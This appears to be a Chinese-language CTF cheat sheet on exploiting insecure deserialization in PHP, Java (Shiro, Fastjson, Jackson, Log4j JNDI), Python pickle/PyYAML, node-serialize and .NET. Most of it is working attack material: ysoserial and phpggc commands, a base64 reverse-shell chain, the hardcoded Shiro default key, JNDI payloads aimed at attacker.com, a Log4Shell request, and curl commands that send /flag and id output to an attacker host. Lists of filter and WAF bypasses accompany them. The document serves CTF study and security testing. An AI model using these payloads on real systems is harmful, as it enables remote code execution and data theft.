---
title: "CTF Web - 反序列化深度利用"
categories:
  - web
topics:
  - "insecure deserialization"
  - "PHP unserialize"
  - "POP chain"
  - "Java gadget"
  - "Shiro"
  - "Fastjson"
  - "pickle"
signals:
  - "rO0AB"
  - "aced0005"
  - "O:4:"
  - "rememberMe"
  - "__wakeup"
  - "pickle"
  - "ysoserial"
load_when: "题目出现序列化字符串、二进制魔术头、rememberMe/ViewState 类 cookie，或代码里调用 unserialize/readObject/pickle.loads 时。"
---
# CTF Web — 反序列化深度利用

> **适用版本**: PHP 7.x/8.x, Java 8–21 (CommonsCollections 3.1–4.0), Shiro 1.x, Fastjson 1.2.x, Jackson-databind 2.x, Log4j2 2.0–2.16, Python 3.x pickle, Node.js node-serialize 0.0.4, .NET Framework 4.x
> **最后更新**: 2026-11-28
> **覆盖**: PHP POP 链构造, Java CC/CB/Shiro/Fastjson, JNDI 与 Log4j, pickle/PyYAML, node-serialize, ysoserial.net, 版本矩阵与工具
> **参考**: OWASP Cheat Sheet, PortSwigger, ysoserial, phpggc, NVD

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [PHP 序列化与 POP 链](#php-序列化与-pop-链)
  - [Java 反序列化与 Shiro](#java-反序列化与-shiro)
  - [Fastjson 与 Jackson](#fastjson-与-jackson)
  - [JNDI 与 Log4j](#jndi-与-log4j)
  - [Python pickle](#python-pickle)
  - [Node 序列化](#node-序列化)
  - [.NET 反序列化](#net-反序列化)
- [攻击链与解题流程](#攻击链与解题流程)
  - [Step 1：确认数据格式](#step-1确认数据格式)
  - [Step 2：定位可控入口](#step-2定位可控入口)
  - [Step 3：构造或复用 gadget](#step-3构造或复用-gadget)
  - [Step 4：打通回连与命令](#step-4打通回连与命令)
  - [Step 5：无回显与外带](#step-5无回显与外带)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

反序列化题的第一步不是构造 payload，而是判断「这段数据是哪种序列化格式」。CTF 里它通常出现在 cookie、隐藏表单字段、上传的配置文件、Redis 缓存值、或者 `?data=` 参数里。

| 特征 | 格式 | 语言 |
|------|------|------|
| `O:4:"User":2:{...}` | PHP serialize | PHP |
| `a:2:{i:0;s:3:"abc";}` | PHP serialize 数组 | PHP |
| `rO0AB...`（base64 后） | Java 序列化流 | Java |
| 字节 `AC ED 00 05` | Java 序列化流 | Java |
| `AAEAAAD/////` | .NET BinaryFormatter | .NET |
| `\x80\x04\x95` 或 `\x80\x03` | pickle protocol 4/3 | Python |
| `_$$ND_FUNC$$_function(){...}` | node-serialize | Node.js |
| `!!python/object/apply:os.system` | PyYAML unsafe load | Python |
| `__VIEWSTATE` 表单字段 | ASP.NET ViewState | .NET |

判断顺序：先 `base64 -d` 看魔术字节，再 `hexdump -C | head`；PHP 数据是明文 ASCII，Java/.NET 是二进制，pickle 以 `\x80` 开头。拿到格式后立刻找源码——CTF 的 gadgets 通常就在题目附件里，不需要凭空猜。

---

## 核心知识点

### PHP 序列化与 POP 链

PHP 序列化的语法是「类型:长度:值」。对象是 `O:类名长度:"类名":属性数:{属性}`，数组是 `a:元素数:{...}`。

```php
O:4:"User":2:{s:4:"name";s:5:"admin";s:5:"admin";b:1;}
```

可见性决定属性名前的 `\0` 前缀：

| 可见性 | 序列化后的键 |
|--------|--------------|
| public | `s:4:"name"` |
| protected | `s:7:"\0*\0name"` |
| private | `s:7:"\0User\0name"` |

POP 链的本质是「魔术方法 → 可控方法调用 → 危险函数」：

| 魔术方法 | 触发时机 |
|----------|----------|
| `__wakeup()` | `unserialize()` 立即触发 |
| `__destruct()` | 对象销毁时（脚本结束必触发） |
| `__toString()` | 对象被当字符串使用（`echo`、拼接） |
| `__call()` | 调用不存在的方法 |
| `__get()` / `__set()` | 读/写不存在或不可见属性 |
| `__invoke()` | 对象被当函数调用 |

一条典型链长这样：`__destruct` 里 `$this->obj->close()` → 目标类无 `close` 触发 `__call` → `__call` 里 `call_user_func($this->cb, $this->arg)` → sink 是 `system`。

构造 POP 链的流程：

1. 全局搜索 sink：`system`、`exec`、`eval`、`assert`、`include`、`file_put_contents`、`call_user_func`。
2. 反向找「谁能调用这个 sink 且参数可控」——通常是一个 `__call`/`__get`。
3. 再反向找「谁能触发上一步的对象」——`__destruct`/`__wakeup`。
4. 从入口类的属性开始拼 `O:` 字符串，注意长度前缀必须精确到字节。

`__wakeup` 的经典绕过（PHP < 5.6.25 / 7.0.10，CVE-2016-7124）：属性数写大一位，`unserialize` 会跳过 `__wakeup` 直接创建对象：

```php
O:4:"User":3:{s:4:"name";s:5:"admin";}
```

另一条路是 `Serializable` 接口：

```php
C:4:"User":8:{s:5:"hello"}
```

手写容易错长度，用脚本生成：

```python
import re

def php_serialize(obj):
    """极简生成器：只处理 dict/list/str/int/bool"""
    if isinstance(obj, bool):
        return "b:%d;" % int(obj)
    if isinstance(obj, int):
        return "i:%d;" % obj
    if isinstance(obj, str):
        b = obj.encode()
        return 's:%d:"%s";' % (len(b), obj)
    if isinstance(obj, list):
        body = "".join(php_serialize(v) for v in obj)
        return "a:%d:{%s}" % (len(obj), body)
    if isinstance(obj, dict):
        body = "".join(php_serialize(k) + php_serialize(v) for k, v in obj.items())
        return "a:%d:{%s}" % (len(obj), body)
    raise TypeError(obj)

print(php_serialize({"name": "admin", "is_admin": True}))
```

现成链直接用 phpggc，不要手搓：

```bash
phpggc -l                                   # 列出所有链
phpggc Laravel/RCE9 system id -b            # base64 输出
phpggc Monolog/RCE1 system 'cat /flag' -u   # urlencode 输出
phpggc -p phar ThinkPHP/RCE1 system id -o p.phar   # phar 元数据
```

### Java 反序列化与 Shiro

Java 的入口是 `ObjectInputStream.readObject()`。payload 是二进制流，base64 后以 `rO0AB` 开头（`AC ED 00 05` 的 base64 前缀）。

检测先打 URLDNS：它不需要任何 gadget 依赖，只会在反序列化时发起一次 DNS 查询，用来确认「这里真的在反序列化」。

```bash
java -jar ysoserial.jar URLDNS "http://xxxx.dnslog.cn" > urldns.bin
```

确认后按 classpath 选链：

| 依赖 | 常用链 | 命令 |
|------|--------|------|
| CommonsCollections 3.1–3.2.2 | CommonsCollections5/6 | `ysoserial.jar CommonsCollections6 'id'` |
| CommonsBeanutils | CommonsBeanutils1 | 无 CC 依赖时的首选 |
| Groovy | Groovy1 | 需要 groovy-all |
| Spring | Spring1/Spring2 | 需要 spring-core |
| JDK 自带 | JRMPClient | 二次打 JRMP 服务 |

Shiro 的特征是 `rememberMe` cookie：`rememberMe=deleteMe` 探测服务端是否启用；payload 用 AES-CBC 加密后 base64，默认 key `kPH+bIxk5D2deZiIxcaaaA==`（CVE-2016-4437，Shiro < 1.2.5 使用硬编码默认密钥）。

```python
# 用 ysoserial 生成 + Shiro AES 加密的伪代码流程
# 1) java -jar ysoserial.jar CommonsBeanutils1 "id" > payload.bin
# 2) AES/CBC/PKCS5Padding，key=base64.b64decode("kPH+bIxk5D2deZiIxcaaaA==")，IV 取密文前 16 字节
# 3) base64(IV + ciphertext) 放入 rememberMe
```

实际打的时候用现成工具（ShiroAttack2 等）比手写快，手写只用于理解密文结构与排查 padding 错误。

### Fastjson 与 Jackson

Fastjson 的 `autoType` 会把 JSON 里的 `@type` 实例化成任意类。最常用的探测 payload 是 JdbcRowSetImpl + JNDI：

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker.com:1389/Exploit","autoCommit":true}
```

版本越新限制越多：`1.2.25`–`1.2.41` 可 `L` 前缀绕过，`1.2.42` 用双写 `LL...;;`，`1.2.47` 用 `java.lang.Class` 缓存绕过，`1.2.68` 用 `AutoCloseable`，`1.2.80` 用 `Throwable` 子类。这些细节随版本变化极快，实战优先用工具自动匹配（如 `JYso`、`marshalsec` 配合 ysoserial）。

Jackson 的入口是 `enableDefaultTyping()` 或 `@JsonTypeInfo`。payload 形式是数组：

```json
["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://attacker.com:1389/Exploit","autoCommit":true}]
```

Jackson 的 gadget 依赖 `jackson-databind` 版本与 classpath，常见组合是 `JdbcRowSetImpl`、`TemplatesImpl`、`BadAttributeValueExpException`。检测阶段先发一个非法类型看报错里是否出现 `com.fasterxml.jackson`，确认是 Jackson 再选链。

### JNDI 与 Log4j

JNDI 注入本身不是反序列化，但它是 Java 反序列化链的「最后一公里」：gadget 只负责触发 `InitialContext.lookup(url)`，真正的代码加载由 LDAP/RMI 服务完成。

```java
new InitialContext().lookup("ldap://attacker.com:1389/Exploit");
```

JDK 8u191 / 8u121 之后 `com.sun.jndi.ldap.object.trustURLCodebase=false` 与 `trustSerialData` 限制远程加载，传统「LDAP 返回 Reference 指向远程 class」失效。绕过方向：

- 用 `LDAP` 返回本地已存在的 `BeanFactory` + `ELProcessor`（Tomcat 环境）；
- 用 `RMI` + `UnicastRemoteObject` 的本地 gadget；
- 直接借 `Log4j2` 的 lookup 能力执行 `jndi:` 之外的表达式。

Log4j2 的 CVE-2021-44228 影响 2.0-beta9 到 2.15.0：任何被日志记录的字符串都会解析 `${jndi:...}`，包括 `User-Agent`、`X-Api-Version`、URL 路径。

```http
GET / HTTP/1.1
Host: t
User-Agent: ${jndi:ldap://attacker.com:1389/a}
```

2.15.0 修了 JNDI 但仍有 `2.16.0` 前的 `MessagePatternConverter` 绕过；2.17.0 才彻底禁用递归 lookup。检测时用 DNS 外带确认（`${jndi:dns://xxx.dnslog.cn/a}`），比直接打 LDAP 更安全。

### Python pickle

pickle 是栈式虚拟机，`__reduce__` 决定反序列化时调用什么：

```python
import pickle, os

class Exploit:
    def __reduce__(self):
        return (os.system, ("id",))

print(pickle.dumps(Exploit()))
# b'\x80\x04\x95...cos\nsystem\n...'
```

手写 payload 可以用 opcode：

```
cos
system
(S'id'
tR.
```

`pickletools.dis()` 能反汇编，`fickling` 能做静态分析与 payload 生成。PyYAML 的 `yaml.load()`（非 `safe_load`）支持 `!!python/object/apply`：

```yaml
!!python/object/apply:os.system ["id"]
```

Flask 的 session 是签名而非 pickle，但 Django 的 signed cookie、`django.core.signing` 在 `SECRET_KEY` 泄露后可伪造，链到 `pickle.loads` 的入口常出现在缓存与任务队列（Celery）里。

### Node 序列化

node-serialize 0.0.4 的 `unserialize()` 会 `eval` 带 `_$$ND_FUNC$$_` 前缀的字符串；末尾加 `()` 立即执行：

```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}
```

`serialize-javascript` 本身只负责序列化，但如果应用把结果拼进 `eval`/`new Function`，同样可打。检测时先发一个 benign 的 `_$$ND_FUNC$$_function(){return 1}()`，看返回值是否被求值。

### .NET 反序列化

.NET 的入口是 `BinaryFormatter`、`LosFormatter`、`ObjectStateFormatter`、`NetDataContractSerializer`。数据以 `AAEAAAD/////` 开头，ASP.NET 的 `__VIEWSTATE` 是 base64 后的 LosFormatter/ObjectStateFormatter 数据。

```bash
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -o base64 -c "cmd /c whoami"
ysoserial.exe -g ActivitySurrogateSelector -f ObjectStateFormatter -o base64 -c "calc"
ysoserial.exe -g TextFormattingRunProperties -f BinaryFormatter -o raw -c "whoami"
```

ViewState 还依赖 `machineKey`：若题目泄露了 `validationKey`/`decryptionKey`（常见于 `web.config` 泄露），可以本地生成合法 ViewState 再塞入 gadget；没有 machineKey 时只能找 `EnableViewStateMac=false` 的配置错误。

---

## 攻击链与解题流程

### Step 1：确认数据格式

```bash
echo 'rO0ABXNy...' | base64 -d | xxd | head -3
# 00000000: aced 0005 7372 0011 ...   → Java
echo 'TzozOiJVc2VyIjoy...' | base64 -d
# O:3:"User":2:{...}                 → PHP
```

PHP 数据有时被 urlencode 或二次 base64，先 `urldecode` 再判断。Java 数据被 gzip 压缩时开头是 `1f 8b`，需要先解压。

### Step 2：定位可控入口

| 入口 | 说明 |
|------|------|
| Cookie / Header | `rememberMe`、自定义 `data=`、`X-Auth` |
| 隐藏表单 | `__VIEWSTATE`、`__EVENTVALIDATION` |
| 参数 | `?data=`、`?file=`（phar 元数据） |
| 上传文件 | phar、序列化配置文件、`.pickle` 模型 |
| 缓存/队列 | Redis 里的 pickle、Celery 任务 |

CTF 里源码往往直接给出 `unserialize($_COOKIE['data'])` 或 `readObject()`，先读源码确认「哪一段字节被反序列化」，再决定从哪个字段注入。

### Step 3：构造或复用 gadget

- PHP：先 `phpggc -l` 看框架，再选链；无框架时手写 POP。
- Java：`ysoserial` 逐条试，报 `ClassNotFoundException` 说明缺依赖，换链而不是硬凑。
- Python：自定义 `__reduce__`，或 `pickletools` 手工拼 opcode。
- .NET：`ysoserial.exe -g` 列表逐个试，配合 `-f` 选格式化器。

### Step 4：打通回连与命令

命令执行型的 gadget 通常直接 `Runtime.exec`，没有 shell，管道与重定向会失效：

```bash
# 不行：Runtime.exec("cat /flag | base64")
# 可行：bash -c "cat /flag | base64"
```

Java 链里常用 `bash -c {echo,<base64>}|{base64,-d}|{bash,-i}` 的形式绕空格与特殊字符。

### Step 5：无回显与外带

```bash
# DNS 外带（最稳，穿透出网限制）
curl "http://$(cat /flag | base64 -w0).attacker.com"
# Java 侧
bash -c "curl http://attacker.com/$(id | base64 -w0)"
```

无出网时走时间盲：`sleep 5` 命中则说明命令执行成功，再用 `if [ $(cut -c1 /flag) = 'f' ]; then sleep 5; fi` 逐字符判断。

---

## 常见变体与绕过

### PHP 侧

| 防御 | 绕过 |
|------|------|
| 过滤 `O:` | 用 `C:`（Serializable）或 `a:` 数组包裹对象 |
| 过滤 `__wakeup` | 属性数不匹配（CVE-2016-7124） |
| `preg_match` 拦类名 | 大小写、`+` 号、`\0` 前缀混淆 |
| 只允许 `unserialize` 白名单 | 找白名单内的类，用它的 `__destruct` 起链 |
| `phar.readonly=On` | 用 `-d phar.readonly=0` 生成，或直接改二进制 |

### Java 侧

- 黑名单绕过：`TemplatesImpl` 的 `_bytecodes`、`BadAttributeValueExpException` 的 `val` 字段、`javax.management.BadAttributeValueExpException` 读 `toString`。
- `readObject` 被重写：用 `AnnotationInvocationHandler` 的 `memberValues`，或 `PriorityQueue` 的比较器。
- 高版本 JDK 模块限制：`--add-opens` 缺失时改用不依赖反射的链（如 `CommonsBeanutils1`）。
- Shiro key 非默认：从 `shiro.ini`、`web.xml`、环境变量、源码泄露里找；找不到就试常见 key 字典。

### 传输与编码

- Base64 → URL encode → gzip，逐层还原再判断格式。
- Cookie 值被 WAF 拦：换 `Cookie` 大小写、加 `;` 分隔、分块发送。
- PHP session 反序列化：`session.serialize_handler=php_serialize` 时 `|` 分隔，构造 `|O:...` 注入。

---

## 工具与脚本模板

| 工具 | 用途 | 地址 |
|------|------|------|
| ysoserial | Java gadget 生成 | github.com/frohoff/ysoserial |
| ysoserial.net | .NET gadget 生成 | github.com/pwntester/ysoserial.net |
| phpggc | PHP 框架 POP 链 | github.com/ambionics/phpggc |
| marshalsec | JNDI/LDAP/RMI 利用服务 | github.com/mbechler/marshalsec |
| fickling | pickle 静态分析与生成 | github.com/trailofbits/fickling |
| JNDIExploit | JNDI 打点一体化 | github.com/veracode-research/JNDIExploit |

### PHP POP 链脚本骨架

```php
<?php
class A {
    public $cmd = "id";
    public function __destruct() { $this->run(); }
    public function run() { system($this->cmd); }
}

echo urlencode(serialize(new A()));
```

### Java 快速验证

```bash
# 1. 确认反序列化点（URLDNS）
java -jar ysoserial.jar URLDNS "http://test.dnslog.cn" | base64 -w0

# 2. 选链打命令
java -jar ysoserial.jar CommonsCollections6 'bash -c {echo,aWQ=}|{base64,-d}|{bash,-i}' | base64 -w0

# 3. Shiro：生成后 AES 加密（工具或脚本）
```

### pickle 反序列化检测

```python
import pickle, pickletools, sys

data = open(sys.argv[1], "rb").read()
pickletools.dis(data)          # 反汇编，看 GLOBAL/REDUCE 指向哪个函数
print(pickle.loads(data))      # 仅在隔离环境执行
```

---

## 易错点与验证

| 现象 | 原因 | 处理 |
|------|------|------|
| PHP payload 报 `unserialize(): Error at offset` | 长度前缀与字节数不符 | 用 `strlen()` 重算，注意 `\0` 与中文 UTF-8 字节数 |
| Java 报 `ClassNotFoundException` | classpath 缺依赖 | 换不依赖该库的链（CB1、URLDNS） |
| Java 报 `InvalidClassException` | `serialVersionUID` 不匹配 | 用目标版本编译或换链 |
| Shiro 回 `deleteMe` 但 payload 无效 | key 不对或 AES 模式错 | 确认 CBC/PKCS5、IV 取密文前 16 字节 |
| Fastjson 无反应 | `autoType` 关闭或版本已修 | 换 `@type` 变体，先测 `java.lang.AutoCloseable` |
| JNDI 打不通 | JDK 版本禁用远程 codebase | 改用本地 BeanFactory 或二次反序列化 |
| pickle payload 无输出 | `os.system` 输出不进响应 | 改 `subprocess.check_output` 或外带 |
| .NET ViewState 校验失败 | machineKey 未知 | 找泄露的 `web.config`，或放弃该入口 |

验证顺序：先证明「数据被反序列化」（URLDNS/DNS 外带）→ 再证明「gadget 触发」（`sleep`）→ 最后取数据。不要一上来就打 RCE，失败时分不清是「入口没触发」还是「链不对」。

---

## 进阶方向

- phar 反序列化：`phar://` 在文件操作时触发元数据反序列化，配合任意文件上传/读取，是 PHP 题的高频组合。
- Session 反序列化：`session.upload_progress` + LFI，或 `php_serialize` 处理器下的 `|` 注入。
- JNDI 新利用：`ldap://` 返回 `javaSerializedData` 属性触发二次反序列化（JDK 8u191+ 仍可）。
- 内存马：Java 反序列化后注入 Filter/Listener，CTF 里少见但真实攻防常见。
- Gadget 挖掘：用 `CodeQL`/`tabby` 做调用图分析，从 sink 反推链。

---

## 参考来源

- [OWASP Cheat Sheet — Deserialization](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html) — 访问于 2026-11-28
- [OWASP WSTG — Testing for Insecure Deserialization](https://wstg.owasp.org/latest/11-Injection/22-Insecure_Deserialization/) — 访问于 2026-11-28
- [PortSwigger — Insecure deserialization](https://portswigger.net/web-security/deserialization) — 访问于 2026-11-28
- [PortSwigger — Exploiting insecure deserialization](https://portswigger.net/web-security/deserialization/exploiting) — 访问于 2026-11-28
- [ysoserial](https://github.com/frohoff/ysoserial) — 访问于 2026-11-28
- [ysoserial.net](https://github.com/pwntester/ysoserial.net) — 访问于 2026-11-28
- [phpggc](https://github.com/ambionics/phpggc) — 访问于 2026-11-28
- [marshalsec](https://github.com/mbechler/marshalsec) — 访问于 2026-11-28
- [Fickling](https://github.com/trailofbits/fickling) — 访问于 2026-11-28
- [NVD — CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228) — 访问于 2026-11-28
- [Apache Log4j — Security](https://logging.apache.org/log4j/2.x/security.html) — 访问于 2026-11-28
